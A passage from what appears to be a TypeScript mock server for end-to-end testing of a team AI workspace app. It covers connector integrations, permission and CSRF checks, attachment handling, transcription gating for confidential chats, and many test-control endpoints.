  addIntegration(u: User, body: IntegrationInput, scope: 'personal' | 'team', templateId: string | null = null): Integration {
    if (privateHost(new URL(body.url).hostname)) fail('validation', 400, '사내망이나 이 컴퓨터의 주소는 쓸 수 없어요.', { 'body.url': 'private or local address' })
    // like the server: "run without asking" is for team connections only
    if (scope === 'personal' && body.writePolicy === 'allow') fail('validation', 400, '"묻지 않고 실행"은 팀 연결에서만 고를 수 있어요.', { 'body.writePolicy': 'team connections only' })
    const siblings = this.integrations.filter((y) => (scope === 'team' ? y.scope === 'team' : y.ownerId === u.id))
    if (!templateId && siblings.filter((y) => !y.templateId).length >= (scope === 'team' ? 50 : 20)) fail('conflict', 409, '연결을 더 만들 수 없어요.')
    const base = body.slug ?? (body.name.toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 12) || 'conn')
    let slug = base
    for (let n = 2; siblings.some((y) => y.slug === slug); n++) slug = base.slice(0, 12 - String(n).length) + n
    // a template's members sign in through the template's app
    const app = templateId ? null : this.nextApp(body.kind, body.auth, null, body.oauthClient).app
    const x: MockIntegration = {
      oauthClient: app,
      id: uuidv7(), scope, kind: body.kind, name: body.name, slug, url: body.url, auth: body.auth, authHeader: body.auth === 'header' ? body.authHeader ?? null : null,
      account: null, notes: body.kind === 'http' ? body.notes ?? null : null, writePolicy: body.writePolicy, status: 'needs_auth', lastError: null, tools: [], toolsUpdatedAt: null,
      access: scope === 'team' ? body.access ?? NO_ACCESS : null, createdBy: { id: u.id, name: u.name }, createdAt: now(), updatedAt: now(), lastUsedAt: null,
      ownerId: scope === 'personal' ? u.id : null, checks: 0, disabledTools: [], templateId,
    }
    if (body.secret && (body.auth === 'bearer' || body.auth === 'header')) this.integrationSecrets.set(x.id, body.secret)
    this.integrations.push(x)
    // like icon.ts: a connection that is not a listed service gets the staged site icon (the server looks in the background)
    if (this.connectorSiteIcon && !catalogAtUrl(x.url)) this.integrationIcons.set(x.id, { bytes: this.connectorSiteIcon, type: 'image/png', version: sha256Hex(this.connectorSiteIcon).slice(0, 16) })
    this.checkIntegration(x)
    return this.integrationView(x, u)
  }
  /** a program on the team server, started and checked (like service.ts createProgram): two tools, running */
  addProgram(u: User, o: { name: string; scope: 'personal' | 'team'; spec: Integration['local'] & object; secret: string | null; needsLook?: boolean }): Integration {
    const slug = o.name.toLowerCase().replace(/[^a-z0-9]/g, '').slice(0, 12) || 'mcp'
    const x: MockIntegration = {
      id: uuidv7(), scope: o.scope, kind: 'local', name: o.name, slug, url: '', auth: 'none', authHeader: null, account: null, notes: null, writePolicy: 'ask',
      status: o.needsLook ? 'error' : 'connected', lastError: o.needsLook ? connectionSay('program_crashed', 'ko') : null, lastErrorReason: o.needsLook ? 'program_crashed' : null,
      tools: FAKE_MCP_TOOLS.slice(0, 2).map((t) => ({ ...t, enabled: true })), toolsUpdatedAt: now(),
      access: o.scope === 'team' ? { everyone: true, groups: [], users: [] } : null, createdBy: { id: u.id, name: u.name }, createdAt: now(), updatedAt: now(), lastUsedAt: null,
      ownerId: o.scope === 'personal' ? u.id : null, checks: 0, disabledTools: [], templateId: null, local: o.spec,
    }
    if (o.secret) this.integrationSecrets.set(x.id, o.secret)
    this.integrations.push(x)
    this.programs.set(x.id, o.needsLook
      ? { running: false, log: 'npm warn exec The following package was not found and will be installed: @acme/files-mcp@2.4.1\nError: ACME_API_KEY=[hidden] was refused (401 Unauthorized)\n    at connect (/home/conn/.npm/_npx/acme/files-mcp/dist/index.js:41:11)' }
      : { running: true, log: null })
    return this.integrationView(x, u)
  }
  patchIntegration(u: User, id: string, b: IntegrationPatch): Integration {
    const x = this.manageableIntegration(u, id)
    // made from an admin's template: only the member's key and the write rule are theirs (templates.ts)
    if (x.templateId) for (const k of ['name', 'url', 'auth', 'authHeader', 'notes', 'access', 'oauthClient'] as const) if (b[k] !== undefined) fail('validation', 400, '팀이 정한 항목이라 바꿀 수 없어요.', { [`body.${k}`]: 'set by the template' })
    if (b.writePolicy === 'allow' && x.scope !== 'team') fail('validation', 400, '"묻지 않고 실행"은 팀 연결에서만 고를 수 있어요.', { 'body.writePolicy': 'team connections only' })
    if (b.access && x.scope !== 'team') fail('validation', 400, '사용할 사람은 팀 연결에만 정해요.', { 'body.access': 'team connections only' })
    const auth = b.auth ?? x.auth
    const header = auth === 'header' ? (b.authHeader !== undefined ? b.authHeader : x.authHeader) : null
    if (auth === 'header' && !header) fail('validation', 400, undefined, { 'body.authHeader': 'give the header name' })
    const app = x.templateId ? { app: null, changed: false } : this.nextApp(x.kind, auth, x.oauthClient, b.oauthClient)
    // like the server: a sign-in made through one app is never used with another
    const moved = (b.url !== undefined && b.url !== x.url) || auth !== x.auth || app.changed
    x.oauthClient = app.app
    if (b.url !== undefined && privateHost(new URL(b.url).hostname)) fail('validation', 400, '사내망이나 이 컴퓨터의 주소는 쓸 수 없어요.', { 'body.url': 'private or local address' })
    if (b.name !== undefined) x.name = b.name
    if (b.url !== undefined) x.url = b.url
    x.auth = auth
    x.authHeader = header
    if (b.notes !== undefined && x.kind === 'http') x.notes = b.notes
    if (b.writePolicy) x.writePolicy = b.writePolicy
    if (b.access) x.access = b.access
    // like the server: a stored key never follows a connection to another address or sign-in method
    if (moved || b.clearSecret) {
      this.integrationSecrets.delete(x.id)
      x.account = null
    }
    if (b.secret && (auth === 'bearer' || auth === 'header')) this.integrationSecrets.set(x.id, b.secret)
    if (moved) {
      x.tools = []
      x.toolsUpdatedAt = null
    }
    x.updatedAt = now()
    this.checkIntegration(x)
    return this.integrationView(x, u)
  }
  /** the connection check: a "down." host fails, a missing or refused key fails, sign-in is needed until done */
  checkIntegration(x: MockIntegration) {
    const keyed = x.auth === 'bearer' || x.auth === 'header'
    const secret = this.integrationSecrets.get(x.id)
    x.checks++
    // like the server: the reason in words (text.ts reasonText) and its code (lastErrorReason)
    const set = (status: Integration['status'], lastError: string | null, lastErrorReason: string | null = null) => Object.assign(x, { status, lastError, lastErrorReason })
    if (new URL(x.url).hostname.startsWith('down.')) set('error', '서비스가 오류로 답했어요(HTTP 502).', 'http_status')
    else if (new URL(x.url).hostname.startsWith('slow.')) set('error', '서비스가 30초 안에 답하지 않았어요.', 'timeout')
    else if (x.auth === 'oauth' && !secret) set('needs_auth', null)
    else if (keyed && !secret) set('error', '키가 아직 없어요. 키를 넣어 주세요.', 'no_secret')
    else if (keyed && secret === 'wrong-key') set('error', '키가 맞지 않아요. 키 전체를 복사했는지 확인해 주세요.', 'refused')
    else {
      set('connected', null)
      const host = new URL(x.url).hostname
      const many = (n: number) => Array.from({ length: n }, (_, i) => ({ name: `tool_${i}`, title: null, description: `Tool ${i}`, readOnly: i % 2 === 0, enabled: !x.disabledTools.includes(`tool_${i}`) }))
      if (x.kind === 'mcp' && host.startsWith('many.')) {
        // a "many." host offers 186 tools (like Higgsfield): the server keeps them all
        x.tools = many(186)
        delete x.toolsTotal
        x.toolsUpdatedAt = now()
      } else if (x.kind === 'mcp' && host.startsWith('stale.')) {
        // a "stale." host: its first list is the one an older server cut at 100 of 150; checking again saves all 150
        x.tools = many(x.checks > 1 ? 150 : 100)
        if (x.checks > 1) delete x.toolsTotal
        else x.toolsTotal = 150
        x.toolsUpdatedAt = now()
      } else if (x.kind === 'mcp') {
        // like server/src/integrations/connections/store.ts disabledTools: a tool turned off stays off, a new one is on
        x.tools = FAKE_MCP_TOOLS.slice(0, x.checks > 1 ? 3 : 2).map((t) => ({ ...t, enabled: !x.disabledTools.includes(t.name) }))
        x.toolsUpdatedAt = now()
      }
    }
  }

  enginesResponse() {
    return {
      engines: [
        { id: 'claude-code' as const, label: 'Claude Code', enabled: true, authMode: 'local-login' as const, installed: true, version: '2.1.305', status: 'ok' as const, detail: null, models: [{ id: 'claude-sonnet', label: 'Sonnet' }, { id: 'claude-opus', label: 'Opus' }], checkedAt: now() },
        this.codexSignedIn
          ? { id: 'codex' as const, label: 'Codex', enabled: this.codexEnabled, authMode: 'local-login' as const, installed: true, version: '0.163.0', status: 'ok' as const, detail: null, models: [{ id: 'gpt-5.5', label: 'GPT-5.5' }], checkedAt: now() }
          : { id: 'codex' as const, label: 'Codex', enabled: this.codexEnabled, authMode: 'local-login' as const, installed: true, version: '0.163.0', status: 'not_logged_in' as const, detail: 'Run `codex login --device-auth` on the server Mac.', models: [], checkedAt: now() },
        { id: 'api' as const, label: 'API', enabled: this.apiEngineEnabled, authMode: 'api-key' as const, installed: false, version: null, status: 'not_installed' as const, detail: 'Not set up yet. Enter the API address, model and key below.', models: [], checkedAt: now() },
      ],
      defaultEngine: this.settings.defaultEngine,
      defaultModel: this.settings.defaultModel,
      defaultEffort: this.settings.defaultEffort ?? null,
      concurrency: this.settings.concurrency, concurrencyMax: this.cloud ? 3 : 16,
      accounts: [],
      memberChoice: this.memberChoice,
      limitFallback: this.limitFallback,
      limitFallbackAvailable: this.codexEnabled,
    }
  }

  makeAttachment(chatId: string, name: string, data: Uint8Array, mime: string, user: User): Attachment {
    if (this.peopleChats.has(chatId) || this.peopleShared.has(chatId)) {
      // kept with the chat (server/src/chat/chat-files.ts): no team path; a JPEG's Exif (place, camera) cut out, and the
      // answer says how many bytes arrived before that (Attachment.receivedSize, QA TC-2023)
      const k = mime || mimeOf(name) || 'application/octet-stream'
      const clean = withoutExif(data)
      const kept: Attachment & { data: Uint8Array } = { id: uuidv7(), name, path: '', size: clean.byteLength, mime: k, kind: k.startsWith('image/') ? 'image' : /\.(txt|md)$/i.test(name) ? 'text' : 'other', source: 'chat', data: clean }
      this.attachments.set(kept.id, kept)
      const { data: _k, ...shown } = kept
      return clean.byteLength !== data.byteLength ? { ...shown, receivedSize: data.byteLength } : shown
    }
    const a: Attachment & { data: Uint8Array } = { id: uuidv7(), name, path: `users/${user.id}/.attachments/${chatId}/${name}`, size: data.byteLength, mime: mime || 'application/octet-stream', kind: mime.startsWith('image/') ? 'image' : mime.startsWith('audio/') ? 'audio' : 'other', data }
    this.attachments.set(a.id, a)
    this.putFile(a.path, data)
    const { data: _d, ...out } = a
    return out
  }

  /** like the server (component C checkTranscribe): a confidential chat's recording never goes to OpenRouter */
  transcribeGate(chatId: string | undefined) {
    this.transcribeChats.push(chatId ?? null)
    const confidential = chatId ? !!this.chats.find((x) => x.id === chatId)?.confidential : this.allConfidential
    if (confidential && this.speechNow() === 'openrouter' && this.speechKey.set) {
      throw new Fail('forbidden', 403, '기밀 채팅이라서 녹음을 바깥 음성 서비스(OpenRouter)로 보내지 않았어요. 글로 입력해 주세요.', undefined, { reason: 'confidential' })
    }
  }

  transcribeJob(user: User): string {
    const id = uuidv7()
    const slow = this.transcribeProgress
    const wait = slow?.queuedMs ?? 0
    const job: Job = { id, kind: 'transcribe', status: wait ? 'queued' : 'running', progress: null, message: null, result: null, error: null, createdAt: now(), finishedAt: null }
    this.jobs.set(id, job)
    // like the server: a job says when it starts (until then the box says it waits for its turn)
    const started = () => {
      job.status = 'running'
      this.publish({ type: 'job.progress', data: { jobId: id, kind: 'transcribe', progress: null, message: null } })
    }
    if (wait) setTimeout(started, wait)
    else started()
    if (slow) setTimeout(() => this.publish({ type: 'job.progress', data: { jobId: id, kind: 'transcribe', progress: slow.progress, message: slow.message } }), wait + 50)
    setTimeout(() => {
      Object.assign(job, { status: 'done', progress: 1, result: { text: '받아쓴 문장입니다', language: 'ko', durationSec: 2 }, finishedAt: now() })
      this.publish({ type: 'job.done', data: { job } })
    }, slow?.ms ?? 150)
    void user
    return id
  }

  // ---------------- HTTP ----------------
  routes = listEndpoints().map(({ name, ep }) => ({ name, ep, re: new RegExp('^' + ep.path.replace(/:([A-Za-z_]+)/g, '(?<$1>[^/]+)') + '$') }))

  routeOf(method: string, p: string) {
    return this.routes.filter((r) => r.ep.method === method && r.re.test(p)).sort((a, b) => a.ep.path.split(':').length - b.ep.path.split(':').length)[0]
  }

  async handle(req: Request, dist: string): Promise<Response> {
    const url = new URL(req.url)
    const p = url.pathname
    if (p.startsWith('/__test/')) return this.testControl(p, req)
    if (!p.startsWith('/api/')) {
      // /sw.js is rewritten below, so it is asked for as plain text (the build's compressed copy is the same file)
      const plain = p === '/sw.js' ? new Request(req, { headers: withoutHeader(req.headers, 'accept-encoding') }) : req
      const res = serveWeb(plain, { dist, dev: false, devPort: 0, teamIcon: () => this.teamIcon }) ?? new Response('no', { status: 404 })
      return pageHeaders(p === '/sw.js' && res.ok ? await withoutWorkerBadge(res) : res)
    }
    this.log.push(`${req.method} ${p}`)
    // Sign in with Google comes back to the Drive callback address (server/src/routes/drive.ts): its states first
    if (p === '/api/integrations/google-drive/callback' && req.method === 'GET' && this.googleLogin.flows.has(url.searchParams.get('state') ?? '')) return this.googleReturn(req, url)
    // like the server's router: a path written out ("/api/intro-decks/builds") wins over one with a parameter there
    // ("/api/intro-decks/:id")
    const route = this.routeOf(req.method, p)
    try {
      if (!route) return fail('not_found', 404)
      const h = this.handlers[route.name]
      if (!h) return fail('not_found', 404, `mock: ${route.name} not implemented`)
      this.coverage.set(route.name, (this.coverage.get(route.name) ?? 0) + 1)
      if (req.method !== 'GET' && !req.headers.get(CSRF_HEADER)) fail('csrf', 403)
      const ep = route.ep as Endpoint
      const user = this.userOf(req)
      if (ep.auth !== 'public') {
        if (!user) fail('unauthorized', 401)
        if (((ep.auth === 'admin' || ep.auth === 'admin-reauth') && (user!.role === 'member' || user!.role === 'guest')) || ((ep.auth === 'owner' || ep.auth === 'owner-reauth') && user!.role !== 'owner')) fail('forbidden', 403)
        // like the server: a temporary password reaches only the endpoints that change it
        if (user!.mustChangePassword && !ep.allowWhilePasswordChange) fail('password_change_required', 403)
      }
      const params = Object.fromEntries(Object.entries(route.re.exec(p)!.groups ?? {}).map(([k, v]) => [k, decodeURIComponent(v)]))
      const query = Object.fromEntries(url.searchParams.entries())
      if (ep.query && isSchema(ep.query)) {
        const q = ep.query.safeParse(query)
        if (!q.success) fail('validation', 400, JSON.stringify(q.error.issues))
      }
      let body: any
      let file: File | undefined
      if (ep.body && isSchema(ep.body)) {
        // like the server (http/route.ts): an empty body reads as {} (an endpoint whose fields are all optional)
        const text = await req.text()
        const parsed = (ep.body as z.ZodType).safeParse(text.trim() ? JSON.parse(text) : {})
        if (!parsed.success) fail('validation', 400, JSON.stringify(parsed.error.issues))
        body = parsed.data
      } else if (ep.body && (ep.body as { kind: string }).kind === 'multipart') {
        const fd = await req.formData()
        const fields: Json = {}
        for (const [k, v] of fd.entries()) if (typeof v === 'string') fields[k] = v
        const parsed = (ep.body as { fields: z.ZodType }).fields.safeParse(fields)
        if (!parsed.success) fail('validation', 400, JSON.stringify(parsed.error.issues))
        body = parsed.data
        file = fd.get('file') as File
      }
      const out = await h({ user: user!, params, query, body, req, file })
      if (out instanceof Response) return out
      const o = (out && typeof out === 'object' && ('body' in (out as Json) || 'cookie' in (out as Json)) && !('id' in (out as Json)) ? out : { body: out }) as { status?: number; body: unknown; cookie?: string }
      const status = o.status ?? ep.status ?? 200
      const headers: Record<string, string> = { 'content-type': 'application/json' }
      if (o.cookie) headers['set-cookie'] = o.cookie
      if (status === 204 || (!isSchema(ep.response) && (ep.response as { kind: string }).kind === 'empty')) return new Response(null, { status: 204, headers: o.cookie ? { 'set-cookie': o.cookie } : {} })
      // the mock must speak the contract exactly: a mismatch here is a bug in the mock or the contract changed
      const checked = (ep.response as z.ZodType).parse(o.body)
      return new Response(JSON.stringify(checked), { status, headers })
    } catch (e) {
      if (e instanceof Fail) return new Response(JSON.stringify(ApiErrorResponse.parse({ error: { code: e.code, message: e.message, ...(e.fields ? { fields: e.fields } : {}), ...(e.params ? { params: e.params } : {}) } })), { status: e.status, headers: { 'content-type': 'application/json' } })
      console.error('mock error', req.method, p, e)
      return new Response(JSON.stringify({ error: { code: 'internal', message: String(e) } }), { status: 500, headers: { 'content-type': 'application/json' } })
    }
  }

  async testControl(p: string, req: Request): Promise<Response> {
    const body = (await req.json().catch(() => ({}))) as Json
    if (p === '/__test/coverage') {
      // {method, path}: a request the page's own route answered in the browser (an e2e spec's page.route, rooms-mock.ts),
      // reported by test/e2e/coverage-report.ts so its endpoint counts too; without them: the counts so far
      const route = typeof body.method === 'string' && typeof body.path === 'string' ? this.routeOf(body.method, body.path) : undefined
      if (route) this.coverage.set(route.name, (this.coverage.get(route.name) ?? 0) + 1)
      return body.path === undefined ? Response.json(Object.fromEntries(this.coverage)) : new Response(null, { status: route ? 204 : 404 })
    }
    if (p === '/__test/reset') this.reset({ setup: !!body.setup, teamLocale: Locale.safeParse(body.teamLocale).data, usersFollowTeam: !!body.usersFollowTeam, mustChange: typeof body.mustChange === 'string' ? body.mustChange : undefined, withAdmin: !!body.withAdmin })
    else if (p === '/__test/chrome') {
      // {username?, links: [{label, online?, lastSeenAt?, sites?, onlyListed?, allSites?, history?, available?, notConnected?}]}: that person's (else everyone's)
      // linked browser profiles
      // (appProfile: which profile of which computer, docs/decisions/20261201-device-facts-phase0.md)
      const links = (Array.isArray(body.links) ? body.links : []) as { label: string; email?: string; browser?: string; appProfile?: string; online?: boolean; lastSeenAt?: string | null; sites?: string[]; onlyListed?: boolean; allSites?: boolean; history?: boolean; available?: boolean; notConnected?: 'no_app' | 'old_app' | 'unknown' }[]
      for (const u of this.users.filter((x) => body.username === undefined || x.username === body.username)) {
        // history / available / notConnected: as a newer server sends them (left out: as an older one)
        this.chromeLinks.set(u.id, links.map((l, i) => ({ id: `chrome-${u.id}-${i}`, label: l.label, email: l.email ?? null, browser: l.browser ?? null, ...(l.appProfile ? { appProfile: l.appProfile } : {}), createdAt: now(), lastSeenAt: l.lastSeenAt ?? null, online: l.online === true, version: '0.1.0', sites: l.sites ?? [], onlyListed: l.onlyListed === true, allSites: l.allSites === true, allSitesOffered: true, ...(l.history !== undefined ? { history: l.history } : {}), ...(l.available !== undefined ? { available: l.available } : {}), ...(l.notConnected ? { notConnected: l.notConnected } : {}) })))
      }
    } else if (p === '/__test/browser-ask') {
      // {username?, id?, kind?, always?, url?, profile?, client?}: an open question for that person (else the first user)
      const u = this.users.find((x) => body.username === undefined ? true : x.username === body.username)
      if (u) {
        const id = typeof body.id === 'string' ? body.id : uuidv7()
        const url = typeof body.url === 'string' ? body.url : 'https://example.com/'
        const kind = body.kind === 'address' || body.kind === 'office' ? body.kind : 'site'
        this.browserAsks.set(id, { userId: u.id, decision: null, view: {
          id, client: { name: typeof body.client === 'string' ? body.client : 'Claude Code', connectedAt: now(), connectionId: 'conn-1' },
          profile: typeof body.profile === 'string' ? body.profile : 'Work', host: new URL(url).hostname, url, kind,
          always: body.always !== false, site: kind === 'site' ? new URL(url).hostname : null, ...(body.allSites === true ? { allSites: true, allProfiles: true } : {}), expiresAt: new Date(Date.now() + 10 * 60_000).toISOString(),
        } })
      }
    } else if (p === '/__test/drop-ws') for (const ws of this.sockets) ws.close(WsClose.serviceRestart, 'restart')
    else if (p === '/__test/file-list') this.fileList = { ...this.fileList, ...(body as Partial<FileListStatus>) }
    else if (p === '/__test/handover') {
      if (typeof body.flag === 'boolean') this.handover.flag = body.flag
      if (body.recovery !== undefined) this.handover.recovery = body.recovery as HandoverRecovery | null
      if (Array.isArray(body.connections)) this.handover.connections = body.connections as MockServer['handover']['connections']
      if (body.race === true) this.handover.race = true
    }
    else if (p === '/__test/typing' && req.method === 'GET') return Response.json({ sent: this.typingSent })
    else if (p === '/__test/typing') {
      // {roomId, threadRootId?, userId, typing}: someone else writes (or stopped) in that place
      const frame = JSON.stringify(RoomTypingFrame.parse({ type: 'room.typing', roomId: body.roomId, threadRootId: body.threadRootId ?? null, userId: body.userId, typing: body.typing !== false }))
      for (const ws of this.sockets) ws.send(frame)
    }
    else if (p === '/__test/presence' && req.method === 'GET') return Response.json({ sent: this.presenceSent })
    else if (p === '/__test/presence') {
      // {people: [{id, state}]}: a change, told to every socket like the server's presence frame ('offline' takes one out)
      const people = (body.people as { id: string; state: 'online' | 'away' | 'offline' }[]) ?? []
      for (const x of people) {
        if (x.state === 'offline') this.presence.delete(x.id)
        else this.presence.set(x.id, x.state)
      }
      const frame = JSON.stringify(PresenceFrame.parse({ type: 'presence', full: false, people }))
      for (const ws of this.sockets) ws.send(frame)
    }
    else if (p === '/__test/status') {
      // {user: username, status: SetStatusBody | null, raw?: {...the row}}: someone's status, told to every window like
      // the server's notice; `raw` puts a row as it is (a status that ends in a moment, one that started)
      const u = this.users.find((x) => x.username === body.user) ?? fail('not_found', 404)
      if (body.raw) this.statuses.set(u.id, body.raw as never)
      else if (body.status) this.setStatus(u.id, SetStatusBody.parse(body.status), 'ko')
      else this.statuses.delete(u.id)
      this.publish(PROFILE_CHANGED)
    }
    else if (p === '/__test/status-clock') this.statusClock = body.at == null ? null : Date.parse(String(body.at))
    else if (p === '/__test/server-version') this.serverVersion = String(body.version)
    else if (p === '/__test/upload-delay') this.uploadDelayMs = Number(body.ms)
    else if (p === '/__test/file-rank' && req.method === 'GET') return Response.json(this.fileRankCalls)
    else if (p === '/__test/organize' && req.method === 'GET') return Response.json({ calls: this.organizeCalls, organized: this.filesOrganized, formSkills: this.formSkillCalls })
    else if (p === '/__test/organize') this.organize = { ai: (body.ai as typeof this.organize.ai | undefined) ?? 'done', project: (body.project as typeof this.organize.project | undefined) ?? null }
    else if (p === '/__test/program') {
      // a program on the team server (body.scope, body.name, body.needsLook), added by `as` (default the owner);
      // {ready}: whether this server runs programs
      if (body.ready !== undefined) this.programsReady = !!body.ready
      if (typeof body.name === 'string') {
        const owner = this.users.find((u) => (typeof body.as === 'string' ? u.username === body.as : u.role === 'owner')) ?? this.users[0]!
        const i = this.addProgram(owner, { name: body.name, scope: body.scope === 'personal' ? 'personal' : 'team', needsLook: !!body.needsLook,
          spec: { adapter: 'mcp', command: 'npx', args: ['-y', '@acme/files-mcp@2.4.1', '--api-key', { secret: 'API_KEY' }], env: ['ACME_REGION'], runsOn: 'server' }, secret: '{"API_KEY":"k","ACME_REGION":"eu"}' })
        return Response.json({ id: i.id })
      }
    }
    else if (p === '/__test/connector-icon') this.connectorSiteIcon = typeof body.png === 'string' ? new Uint8Array(Buffer.from(body.png, 'base64')) : null
    else if (p === '/__test/site-icon') {
      this.siteIcon = typeof body.png === 'string' ? new Uint8Array(Buffer.from(body.png, 'base64')) : null
      this.siteIconAiMs = typeof body.aiMs === 'number' ? body.aiMs : null
    }
    else if (p === '/__test/brand-photos') {
      const b64 = (x: unknown) => new Uint8Array(Buffer.from(String(x), 'base64'))
      this.brandPhotos = Array.isArray(body.photos) ? body.photos.map(b64) : []
      this.brandLogoPicture = typeof body.logo === 'string' ? b64(body.logo) : null
    }
    else if (p === '/__test/file-rank') this.fileRank = { ai: (body.ai as typeof this.fileRank.ai | undefined) ?? 'done', delayMs: Number(body.delayMs ?? 0) }
    else if (p === '/__test/artifact-edit-pace') this.artifactEditMs = Number(body.ms ?? 1500)
    else if (p === '/__test/deck-pace') {
      this.deckPaceMs = Number(body.ms ?? 40)
      this.deckThumbs = body.thumbs !== false
      this.deckTier = body.tier === 'standard' || body.tier === 'deep' ? body.tier : 'quick'
    }
    else if (p === '/__test/cloud') this.cloud = body.on !== false
    // {percent, roomsBytes?}: the 80 % / 95 % notice in every owner's and admin's Inbox (server/src/notifications/service.ts notifyStorageFilling)
    else if (p === '/__test/storage-notice') for (const u of this.users.filter((x) => (x.role === 'owner' || x.role === 'admin') && x.status === 'active')) this.note(u.id, { kind: 'storage_filling', percent: Number(body.percent), roomsBytes: body.roomsBytes == null ? null : Number(body.roomsBytes) })
    else if (p === '/__test/google-apps') { this.googleApps.control(body); this.settleServiceRequests() }
    else if (p === '/__test/google-login') {
      // {client?: 'here' | 'elsewhere' | null, account?: {sub, email}}: Sign in with Google (freshGoogleLogin)
      if (body.client !== undefined) this.googleLogin.client = body.client === 'here' || body.client === 'elsewhere' ? body.client : null
      if (body.account) this.googleLogin.account = body.account as { sub: string; email: string; hd?: string }
      if (body.via === 'own' || body.via === 'service') this.googleLogin.via = body.via
      if (typeof body.reason === 'string') this.googleLogin.reason = body.reason as typeof this.googleLogin.reason
      if (typeof body.lockedOut === 'number') this.googleLogin.lockedOut = body.lockedOut
    }
    else if (p === '/__test/plugin-previous') this.plugins.control(body as { id: string; version: string; trusted: boolean; untrusted?: boolean })
    else if (p === '/__test/member-welcome') {
      this.memberWelcome = (body.welcome as MemberWelcome | null | undefined) ?? null
      this.memberWelcomeHidden = null
      this.organizeFilesRow = body.organizeFiles === true
    }
    else if (p === '/__test/drive-client') { this.driveClient = body.on === false ? 'none' : 'app'; this.settleServiceRequests() }
    else if (p === '/__test/popular-skills') this.popular = (body.items as { path: string; uses: number; users: number }[]) ?? []
    else if (p === '/__test/often-asked') this.oftenAsked = { team: (body.team as string[] | undefined) ?? [], groups: (body.groups as Record<string, string[]> | undefined) ?? {} }
    else if (p === '/__test/team-goal') this.teamGoal = body.goal === null ? null : TeamGoal.parse(body.goal)
    else if (p === '/__test/result-suggestion') this.resultSuggestion = body.suggestion ? (body.suggestion as unknown as import('@mycel/shared/api').ResultSuggestion) : null
    else if (p === '/__test/html-pdf' && req.method === 'GET') return Response.json(this.htmlPdfCalls)
    else if (p === '/__test/html-pdf') this.htmlPdf = body.on !== false
    else if (p === '/__test/team-cli') {
      if ('unavailable' in body) this.teamCli.unavailable = (body.unavailable as import('@mycel/shared/api').TeamCliUnavailable | null) ?? null
      const owner = this.users.find((u) => u.role === 'owner') ?? this.users[0]!
      if (Array.isArray(body.tools)) this.teamCli.tools = (body.tools as Record<string, unknown>[]).map((t) => this.teamCliTool(String(t.id), { id: owner.id, name: owner.name }, t as Partial<import('@mycel/shared/api').TeamCliAdminTool>))
    }
    else if (p === '/__test/dev-env') {
      if (body.network === 'offline') this.devEnvTeam.network = 'offline'
      this.devEnvFullTeamOff = body.fullTeamOff === true
      if (Array.isArray(body.sites)) this.devEnvSites.set(this.users[0]!.id, { sites: (body.sites as string[]).map((host) => ({ host, createdAt: now() })), full: false })
      this.devEnv = { srt: { running: [], waiting: [] } }
    }
    else if (p === '/__test/pack-examples') this.packExamples = (body.examples as typeof this.packExamples | undefined) ?? {}
    else if (p === '/__test/packs-fail') this.packsFail = body.on !== false
    else if (p === '/__test/prepared-fail') this.preparedFail = body.on !== false
    else if (p === '/__test/pack-install-fail') this.packInstallFails = Number(body.times ?? 1)
    else if (p === '/__test/share-hold') this.shareHold = body.on !== false
    else if (p === '/__test/skill-list') this.aiList = SkillsOverview.shape.aiList.parse(body)
    else if (p === '/__test/last-restore') this.lastRestore = (body.last as unknown as import('@mycel/shared/api').LastRestore | null) ?? null
    else if (p === '/__test/push-gateway') this.pushGateway = { ...this.pushGateway, ...(body as Partial<import('@mycel/shared/api').PushGatewaySetting>) }
    else if (p === '/__test/team-address') this.teamAddress = typeof body.address === 'string' ? body.address : null
    else if (p === '/__test/google-own-app') {
      const b = body as Partial<ReturnType<typeof MockServer.freshGoogleOwn>>
      this.googleOwn = { ...this.googleOwn, ...b, ...(b.active && !b.at && !this.googleOwn.at ? { at: now() } : {}) }
      this.googleApps.hosted = this.googleOwn.hosted
      this.googleApps.ownApp = this.googleOwn.hosted && this.googleOwn.active
      if (this.googleOwn.hosted) this.driveClient = 'app'
      this.settleServiceRequests()
    }
    else if (p === '/__test/slack') this.slackOver = { admin: SlackAdmin.partial().parse(body.admin ?? {}), mine: MySlack.partial().parse(body.mine ?? {}) }
    else if (p === '/__test/connection') this.connection = { ...this.connection, ...(body as unknown as Partial<ConnectionStatus>) }
    else if (p === '/__test/speech-host') this.speechHost = { ...this.speechHost, ...(body as unknown as Partial<typeof this.speechHost>) }
    else if (p === '/__test/memory') this.memories.push({ id: uuidv7(), text: String(body.text), sourceChatId: null, createdAt: now() })
    else if (p === '/__test/ai-allowances') this.aiAllowances = ((body.items as unknown[]) ?? []).map((a) => AiAllowance.parse(a))
    else if (p === '/__test/auto-mode') { if (body.team) this.settings.autoMode = body.team as 'off' | 'allowed' | 'default'; this.autoRecent = ((body.recent as unknown[]) ?? []) as MyAutoMode['recent'] }
    // a server event as the server would send it (a room's change card for a turn the spec's page.route answers; a
    // room's room.message.updated after a refused post)
    else if (p === '/__test/publish') this.publish(body.event as unknown as ServerEventInput)
    else if (p === '/__test/schedule') {
      // a scheduled task the owner confirmed on its card (or a template: templateId), for Settings › Scheduled tasks
      const owner = this.users.find((u) => u.role === 'owner')!
      const tpl = typeof body.templateId === 'string' ? body.templateId as 'daily-file-index' | 'weekly-summary' : null
      if (typeof body.runMs === 'number') this.scheduleRunMs = body.runMs
      this.schedules.push({ userId: owner.id, id: uuidv7(), title: String(body.title ?? '주간 회의록 요약'), prompt: String(body.prompt ?? '매주 월요일 shared/회의록 에서 지난주 회의록을 읽고 users/olga/주간요약.md 에 정리해 줘.'),
        repeat: tpl === 'weekly-summary' ? 'weekly' : tpl ? 'daily' : (body.repeat as Schedule['repeat'] | undefined) ?? 'weekly', time: '09:00', weekday: tpl === 'daily-file-index' ? null : 1, day: null, date: null, projectId: null,
        enabled: body.enabled !== false, resumeBlockedReason: null, nextRunAt: body.enabled === false ? null : new Date(Date.now() + 86400_000).toISOString(), lastRunAt: null, lastChatId: null, needsReview: false, reviewSince: null,
        ...(tpl ? { templateId: tpl, templateVersion: 1, sourcePath: 'shared/회의록', outputPath: `users/${owner.id}/reports` } : {}),
        // the kinds of server/src/chat/schedule-timing.ts, and the shared chat a task made there posts in
        ...(Array.isArray(body.weekdays) ? { weekdays: body.weekdays as number[], weekday: (body.weekdays as number[])[0] ?? null } : {}),
        ...(typeof body.everyMinutes === 'number' ? { everyMinutes: body.everyMinutes, date: now().slice(0, 10) } : {}),
        ...(typeof body.cron === 'string' ? { cron: body.cron } : {}),
        ...(body.postsIn && typeof body.postsIn === 'object' ? { postsIn: body.postsIn as { chatId: string; title: string } } : {}),
